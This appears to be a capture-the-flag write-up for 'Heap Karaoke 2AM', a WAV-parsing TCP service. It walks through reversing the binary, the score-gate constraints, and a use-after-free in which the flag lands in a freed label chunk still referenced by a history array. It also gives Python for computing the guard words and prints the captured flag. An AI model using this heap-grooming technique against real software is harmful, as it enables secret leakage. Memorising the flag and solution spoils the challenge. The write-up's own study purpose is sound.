# Heap Karaoke 2AM Writeup

## Overview

The service is a raw-TCP "karaoke judge". Each connection reads one WAV file,
parses its RIFF chunks (`fmt `, `cue `, `LIST/adtl/labl`, `data`, and a custom
`enco`), scores the audio, and prints an encore line if everything checks out.
The only handout beyond the samples is the stripped ELF the service runs.

The flag is never printed directly. Instead:

1. Passing the acoustic **score gate** makes the program `malloc(256)` and copy
   the runtime `FLAG` into that buffer.
2. A duplicate `labl` for the same cue **frees** that cue's first (256-byte)
   label while the label _history_ keeps a pointer to it. The flag's
   `malloc(256)` reclaims the just-freed chunk, so the stale history pointer now
   aliases the flag.
3. A keyed `enco` chunk, once its three guard words match, makes `show_encore`
   print the **first** history entry for the cue — which is the stale pointer,
   now full of flag bytes.

So it's a use-after-free where the "overwrite" is the flag landing in a freed
label slot. The guards are deterministic functions of the file you send, so
they can be recomputed offline.

## Recon

```
$ nc <CHALLENGE_HOST> 22014
Heap Karaoke 2AM
send decimal length, newline, then the WAV bytes
length>
```

It wants a decimal length, a newline, then that many raw bytes. Four samples
ship with the challenge:

| File                      | Behaviour                                                             |
| ------------------------- | --------------------------------------------------------------------- |
| `sample_good.wav`         | passes the score gate, prints a non-flag warmup lyric                 |
| `sample_bad.wav`          | `score rejected` (weak audio)                                         |
| `sample_near_miss.wav`    | `score rejected` with `cues=bad` (a cue one sample off the beat grid) |
| `sample_false_encore.wav` | scores, but `encore off-key` (one guard byte changed)                 |

## Inspecting a good sample

`sample_good.wav` is tiny and standard-ish RIFF:

```
$ xxd sample_good.wav | head -13
00000000: 5249 4646 e004 0000 5741 5645 666d 7420  RIFF....WAVEfmt
00000010: 1000 0000 0100 0100 401f 0000 401f 0000  ........@...@...
00000020: 0100 0800 6375 6520 3400 0000 0200 0000  ....cue 4.......
00000030: 0700 0000 4000 0000 6461 7461 0000 0000  ....@...data....
00000040: 0000 0000 4000 0000 2a00 0000 0002 0000  ....@...*.......
00000050: 6461 7461 0000 0000 0000 0000 0002 0000  data............
00000060: 4c49 5354 6400 0000 6164 746c 6c61 626c  LISTd...adtllabl
00000070: 3300 0000 0700 0000 4c59 523a 5b77 6172  3.......LYR:[war
00000080: 6d75 7020 6368 6f72 7573 2063 616e 6172  mup chorus canar
00000090: 7920 2d20 6e6f 7420 6120 666c 6167 5d20  y - not a flag]
000000a0: 7361 6d70 6c65 0000 6c61 626c 1b00 0000  sample..labl....
000000b0: 2a00 0000 4c59 523a 616e 6368 6f72 2062  *...LYR:anchor b
000000c0: 6561 7420 6d61 726b 6572 0000 6461 7461  eat marker..data
```

- `fmt ` fixes PCM / mono / 8000 Hz / 8-bit.
- `cue ` has two 24-byte records: cue id `7` at sample `0x40` (64) and cue id
  `0x2a` (42) at sample `0x200` (512). Each record's `chunk_id` is `data` and
  its position equals its sample offset.
- `LIST/adtl` carries two `labl` entries, each a little-endian cue id followed by
  `LYR:...` text and a NUL. Lyric text must start with `LYR:` and contain a space.
- `data` is 1024 bytes of 8-bit PCM.

Uploading it prints the first history lyric for cue 7:

```
$ printf '%s\n' "$(stat -c%s sample_good.wav)" | cat - sample_good.wav | nc -q1 <CHALLENGE_HOST> 22014
...
length> encore cue 7: LYR:[warmup chorus canary - not a flag] sample
```

So a normal file can already reach `show_encore`; the puzzle is making that
printed lyric be the flag.

## Reversing the binary

```
$ readelf -h karaoke | grep -E 'Type|Machine'
  Type:                              EXEC (Executable file)
  Machine:                           Advanced Micro Devices X86-64
```

`Type: EXEC` means PIE is off, so addresses are fixed — convenient, though this
solve never needs a fixed address, only an understanding of the allocation flow.
The binary is stripped, so follow PLT calls and string references.

**Label replacement (`add_label`).** When a cue already has a label, the code
frees the old pointer and allocates a replacement, storing the new pointer into
the _next_ history slot:

```
$ objdump -d -M intel karaoke
  401b8c: mov    rdi,QWORD PTR [rsi+rax*1+0x10]   ; old active char*
  401b91: test   rdi,rdi
  401b94: je     401baf
  401ba0: call   401040 <free@plt>                ; free the previous label
  401baf: lea    rdi,[rdx+0x1]                     ; text_len + NUL
  401bbd: call   4010c0 <malloc@plt>              ; allocate the replacement
  ...
  401c16: mov    DWORD PTR [rax],r13d              ; history[n].cue_id
  401c1c: mov    WORD PTR [rax+0x4],dx             ; history[n].text_len
  401c20: mov    QWORD PTR [rax+0x8],rdi           ; history[n].text = new ptr
```

The history array lives at `0x405120` (16-byte records: `cue_id`, `text_len`,
`char *text`) and the active cue table at `0x4052a0`. Crucially the _old_
history entry is never cleared — only the active cue's pointer is updated. So
the first label a cue ever gets stays referenced by `history[0].text` even after
`free()`.

**The secret buffer (`unlock_secret`).** When the score passes, the program
reads `FLAG` from the environment and copies it into a fresh 256-byte buffer:

```
  401f51: call   401030 <getenv@plt>             ; getenv("FLAG")
  ...
  401f82: cmp    rax,0xff                         ; strlen < 256
  401f91: mov    edi,0x100                        ; request 256 bytes
  401f9b: call   4010c0 <malloc@plt>             ; <- reclaims the freed label
  401fa0: mov    QWORD PTR [rip+0x3139],rax        ; secret_slot = ...
```

`malloc(0x100)` is the same size class as a 255-byte lyric (`malloc(255+1)`), so
on glibc's tcache it hands back the most recently freed 256-byte chunk. If we
arrange for `history[0].text` to be a freed 256-byte label at this moment, the
flag lands exactly on top of it. The ELF has no embedded flag
(`strings karaoke | grep CYBLTZ` is empty); it is runtime-only.

## The score gate

`parse_data` enforces the "midnight rules". From the disassembly / behaviour:

- `data` length in `[512, 2048]`, divisible by 64, first and last sample `== 128`
  (silence is 0x80 for unsigned 8-bit PCM).
- Global average absolute amplitude in `[28, 56]`; threshold crossings through
  128 in `[48, 180]`.
- Every 64-byte window: min `<= 104`, max `>= 152`, window average amplitude in
  `[24, 56]`.
- At least two cues with increasing offsets, each with a live label, and each
  landing on a beat: offset `% 16 == 0`, `data[p] == 128`, and the neighbouring
  samples strictly opposite in sign around 128.

A clean construction is sixteen identical 64-sample windows of the shape
`128, 88×15, 128, 168×15, 128, 88×15, 128, 168×15`. That gives average amplitude
37 and 64 crossings, and cues at 64 and 512 sit on the `128` transitions. Moving
a cue to 65 (`sample_near_miss.wav`) breaks `% 16` and yields:

```
length> score rejected: avg_amp=37 zero_crossings=64 windows=ok cues=bad
```

## The heap bug

Put the chunks in this order, with three `labl` entries:

1. `labl` cue **7**, 255-byte lyric → `malloc(256)` = chunk **A**; `history[0].text = A`, `cue7.label = A`.
2. `labl` cue **42**, `LYR:anchor beat marker` → small chunk B (the second
   labelled cue the score gate needs).
3. `labl` cue **7** again, `LYR:second chorus survives` → `free(A)` then
   `malloc(27)` (a _different_ size class, so it does **not** take A back);
   `history[2].text = C`, `cue7.label = C`.

Now A is sitting in the 256-byte tcache bin, and `history[0].text` still points
at it. The `data` chunk is parsed next; its score passes, so `unlock_secret`
calls `malloc(256)` → returns **A** → the flag is copied into A. `history[0]`
now aliases the flag.

`show_encore(7)` walks the history from index 0 and prints the first entry whose
cue id is 7 — that's `history[0].text` = A = flag. (If the replacement label had
reused A, there'd be nothing to leak; the different-size replacement is what
keeps A dangling. The `test_wrong_sized_old_label_does_not_reclaim_secret` /
`test_no_duplicate_label_does_not_leak` checks exercise both failure modes.)

## Deriving the enco guards

`enco` is a 12-byte chunk of three little-endian `uint32`: an obfuscated cue id
and two guard words. All arithmetic is mod 2³². They depend only on data you
control — the scored audio (`score_key`) and the label bytes (`history_key`) —
never on the unknown flag, so you can compute them offline:

```python
score = u32(0x32414D4A ^ len(audio))
for i, s in enumerate(audio):
    score = u32(rotl(score ^ (s + ((i & 0xFF) << 8)), 5) * 0x45D9F3B + 0x27100001)
score ^= u32(avg_amp * 0x00010001) ^ u32(crossings * 0x9E3779B1) ^ u32(2 * 0x51ED270B)

history = 0x48495354
for ordinal, (cue_id, text) in enumerate(labels, start=1):  # all three labels, in order
    history ^= u32(cue_id ^ (len(text) << 16) ^ ordinal)
    for i, b in enumerate(text):
        history = u32(
            rotl(history ^ (b + ((i & 0xFF) << 8)), 9) * 0x7FEB352D + 0x846CA68B
        )

active = u32(0x6C61626C ^ 7)  # hash of the *current* cue-7 label
for b in b"LYR:second chorus survives":
    active = u32(rotl(active ^ b, 7) + 0x165667B1)

encoded_id = u32(7 ^ rotl(score, 3) ^ 0x414D324B)
current_guard = u32(
    rotl(u32(score ^ 7 ^ u32(3 * 0x1F123BB5) ^ active), 11) + 0x2A6D6F6F
)
history_guard = u32(rotl(history ^ score ^ 0x5345544C, 5) + 0x2F6B6F21)
```

The `current_guard` binds the **active** (replacement) label; `history_guard`
binds the full ordered list of original lyric bytes. Changing either one is
rejected:

```
# flip one byte of the active label
length> encore off-key
# flip one byte of the first (historical) label
length> encore setlist mismatch
```

For the reference file: `score_key = 0x9538dcc9`, `history_key = 0x4da5eb92`,
`encoded_id = 0xe88bd400`, `current_guard = 0xd6432dd3`,
`history_guard = 0xaa77d212`.

## Running it

`solve.py` builds the WAV and runs the exchange:

```
$ python solve.py 127.0.0.1 22014
CYBLTZ2026{k4r40k3_4f73r_fr33_51nG5_4g41n}
```

Each connection is a fresh process with a fresh heap, so the grooming is
deterministic and the solve is reliable across workers.

## Flag

```
CYBLTZ2026{k4r40k3_4f73r_fr33_51nG5_4g41n}
```

## Solve script

`solve.py` is standalone (stdlib only). `build_payload()` assembles the RIFF with
the 255-byte victim label, the anchor label, the replacement label, the scored
`data`, and the keyed `enco`; `solve(host, port)` sends `len\npayload` and scrapes
the flag from the response. Run `python solve.py --write exploit.wav` to just dump
the payload.
